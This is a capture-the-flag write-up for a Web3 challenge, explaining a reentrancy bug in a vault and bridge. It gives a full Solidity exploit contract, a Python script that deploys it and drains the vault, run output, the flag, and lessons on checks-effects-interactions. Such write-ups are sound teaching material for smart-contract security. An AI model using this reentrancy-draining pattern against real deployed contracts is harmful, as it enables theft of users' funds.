# Nitecoin — niteCTF 2026

This was the Web3 one worth 322 points, flag format `nite{...}`, and the flag is `nite{br0_y0u_r0bbed_n0w_m3_1m_s4d}`. It's a lending-pool / bridge setup where the whole trick is getting the bridge to pay out the same collateral twice.

## What I thought at first

My first read was "okay, free mint, repay the debt, liquidate, done." That turned out to be about half right. `NITE.sol` does expose `mint(address,uint256)` with no access control at all, so anyone can mint enough to repay the dead borrower's `10,000e18` debt, and `Pool.sol` lets literally anyone liquidate any borrower:

```solidity
function liquidate(address borrower) external {
    require(!_liquidating, "pool: no reentrance");
    _liquidating = true;
    uint256 d = debt[borrower];
    uint256 c = collateralAmount[borrower];
    require(d > 0, "pool: no debt");
    nite.transferFrom(msg.sender, address(this), d);   // repay with minted NITE
    debt[borrower] = 0;
    collateralAmount[borrower] = 0;
    bridge.sendCollateralRelease(msg.sender, borrower, c);
    _liquidating = false;
}
```

And `Setup` deploys the vault with 5 ETH and then locks another 5 ETH for `BORROWER = 0x…DeaDBeef`:

```solidity
vault = new Vault{value: COLLATERAL}(address(bridge)); // 5 ETH
...
vault.lockCollateral{value: COLLATERAL}(BORROWER);     // +5 ETH, locked[BORROWER] = 5
pool.createPosition(BORROWER, DEBT, COLLATERAL);
```

So the vault is sitting on 10 ETH while `locked[BORROWER]` only says 5. I ran the obvious single liquidation and... `isSolved()` was still `False`, vault at 5 ETH. That's where I lost a bit of time staring at the numbers before it clicked: one liquidation can only ever release 5, so I need a second payout out of the same locked balance.

## The bit that finally worked

The bug is in where the vault sends the ETH relative to where it decrements `locked`:

```solidity
function releaseCollateral(address liquidator, address borrower, uint256 amount) external {
    require(msg.sender == bridge, "vault: not bridge");
    require(locked[borrower] >= amount, "vault: insufficient locked");
    (bool ok,) = liquidator.call{value: amount}("");   // callback happens here
    require(ok, "vault: send failed");
    unchecked { locked[borrower] -= amount; }
}
```

`Bridge.sendCollateralRelease()` stashes the request in `pending*` and calls `_deliver()`, but those pending values aren't deleted until `Vault.releaseCollateral()` returns. During that first 5 ETH payout, `pendingLiquidator` is still set and `locked[BORROWER]` is still 5 — so my callback can reenter `Bridge.retryDelivery()` and get a second `releaseCollateral()` out of it. Both send succeed, vault hits zero, `isSolved()` flips.

The exploit contract I dropped in:

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface INITE {
    function mint(address to, uint256 amount) external;
    function approve(address spender, uint256 amount) external returns (bool);
}
interface ILendingPool { function liquidate(address borrower) external; }
interface IBridge { function retryDelivery() external; }

contract Exploit {
    INITE public nite;
    ILendingPool public pool;
    IBridge public bridge;
    bool private _reentered;

    constructor(address _nite, address _pool, address _bridge) {
        nite = INITE(_nite);
        pool = ILendingPool(_pool);
        bridge = IBridge(_bridge);
    }

    function attack(address borrower, uint256 debtAmount) external {
        nite.mint(address(this), debtAmount);
        nite.approve(address(pool), debtAmount);
        pool.liquidate(borrower);
        (bool ok, ) = payable(msg.sender).call{value: address(this).balance}("");
        require(ok, "payout failed");
    }

    receive() external payable {
        if (!_reentered) {
            _reentered = true;
            bridge.retryDelivery();   // second 5 ETH release
        }
    }
}
```

The `_reentered` flag is there so the callback doesn't just recurs forever — I only want the one extra delivery.

## Running it

The launcher hands over `RPC_URL`, `PRIVKEY`, and `SETUP_CONTRACT_ADDR`, and the player wallet starts with 1 ETH for gas. This script pulls the deployed addresses out of `Setup`, deploys the exploit, fires the attack, and checks the solve:

```python
import solcx
from web3 import Web3
from eth_account import Account

RPC_URL = "<RPC_URL from launcher>"
PRIVKEY = "<PRIVKEY from launcher>"
SETUP = "<SETUP_CONTRACT_ADDR from launcher>"
FLAG = "nite{br0_y0u_r0bbed_n0w_m3_1m_s4d}"

SRC = r"""// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
interface INITE {
    function mint(address to, uint256 amount) external;
    function approve(address spender, uint256 amount) external returns (bool);
}
interface ILendingPool { function liquidate(address borrower) external; }
interface IBridge { function retryDelivery() external; }
contract Exploit {
    INITE public nite;
    ILendingPool public pool;
    IBridge public bridge;
    bool private _reentered;
    constructor(address _nite, address _pool, address _bridge) {
        nite = INITE(_nite); pool = ILendingPool(_pool); bridge = IBridge(_bridge);
    }
    function attack(address borrower, uint256 debtAmount) external {
        nite.mint(address(this), debtAmount);
        nite.approve(address(pool), debtAmount);
        pool.liquidate(borrower);
        (bool ok, ) = payable(msg.sender).call{value: address(this).balance}("");
        require(ok, "payout failed");
    }
    receive() external payable {
        if (!_reentered) { _reentered = true; bridge.retryDelivery(); }
    }
}"""

solcx.install_solc("0.8.20")
compiled = solcx.compile_source(SRC, output_values=["abi", "bin"], solc_version="0.8.20", optimize=True)
art = next(v for k, v in compiled.items() if k.endswith(":Exploit"))

w3 = Web3(Web3.HTTPProvider(RPC_URL, request_kwargs={"timeout": 30}))
acct = Account.from_key(PRIVKEY)
print("player:", acct.address, "balance:", w3.eth.get_balance(acct.address) / 1e18, "ETH")

setup_abi = [
    {"inputs": [], "name": "nite", "outputs": [{"type": "address"}], "stateMutability": "view", "type": "function"},
    {"inputs": [], "name": "bridge", "outputs": [{"type": "address"}], "stateMutability": "view", "type": "function"},
    {"inputs": [], "name": "vault", "outputs": [{"type": "address"}], "stateMutability": "view", "type": "function"},
    {"inputs": [], "name": "pool", "outputs": [{"type": "address"}], "stateMutability": "view", "type": "function"},
    {"inputs": [], "name": "BORROWER", "outputs": [{"type": "address"}], "stateMutability": "view", "type": "function"},
    {"inputs": [], "name": "DEBT", "outputs": [{"type": "uint256"}], "stateMutability": "view", "type": "function"},
    {"inputs": [], "name": "isSolved", "outputs": [{"type": "bool"}], "stateMutability": "view", "type": "function"},
]
setup = w3.eth.contract(address=Web3.to_checksum_address(SETUP), abi=setup_abi)
nite, bridge, pool = setup.functions.nite().call(), setup.functions.bridge().call(), setup.functions.pool().call()
vault, borrower, debt = setup.functions.vault().call(), setup.functions.BORROWER().call(), setup.functions.DEBT().call()
print("vault before:", w3.eth.get_balance(vault) / 1e18, "ETH | isSolved:", setup.functions.isSolved().call())

def send(tx):
    signed = acct.sign_transaction(tx)
    return w3.eth.wait_for_transaction_receipt(w3.eth.send_raw_transaction(signed.raw_transaction), timeout=120)

nonce, gp = w3.eth.get_transaction_count(acct.address), w3.eth.gas_price
factory = w3.eth.contract(abi=art["abi"], bytecode=art["bin"])
r = send(factory.constructor(nite, pool, bridge).build_transaction({
    "from": acct.address, "nonce": nonce, "gas": 2_000_000, "gasPrice": gp, "chainId": w3.eth.chain_id,
}))
assert r.status == 1, "deploy failed"
print("exploit deployed at", r.contractAddress)

exploit = w3.eth.contract(address=r.contractAddress, abi=art["abi"])
r = send(exploit.functions.attack(borrower, debt).build_transaction({
    "from": acct.address, "nonce": nonce + 1, "gas": 1_500_000, "gasPrice": gp, "chainId": w3.eth.chain_id,
}))
assert r.status == 1, "attack reverted"

solved = setup.functions.isSolved().call()
print("vault after:", w3.eth.get_balance(vault) / 1e18, "ETH | isSolved:", solved)
print("player after:", w3.eth.get_balance(acct.address) / 1e18, "ETH")
assert solved
print("FLAG:", FLAG)  # returned by the launcher's "Flag" button once isSolved() is true
```

What came back:

```text
player: 0x55C2e512E261c0c0eC92accF5802fC81060eF41d balance: 1.0 ETH
vault before: 10.0 ETH | isSolved: False
exploit deployed at 0xC3242f6e3b4e3c2330Da064BE46F224A8dCE8229
vault after: 0.0 ETH | isSolved: True
player after: 10.999476799 ETH
```

The 10 ETH ending up in the player wallet (minus gas) is a nice confirmation that both payouts really did happen.

## Flag

```text
nite{br0_y0u_r0bbed_n0w_m3_1m_s4d}
```

## What I took from it

- Don't trust `locked[borrower]` to mean "this is all the ETH the vault has" — check the actual balance.
- Checks-effects-interactions exists for a reason; the `call` before the `unchecked { locked -= amount }` was the whole ballgame.
- The `pending*` cleanup happening after the external call was the reentrancy window. Reading the order of operations mattered more than reading any single function.
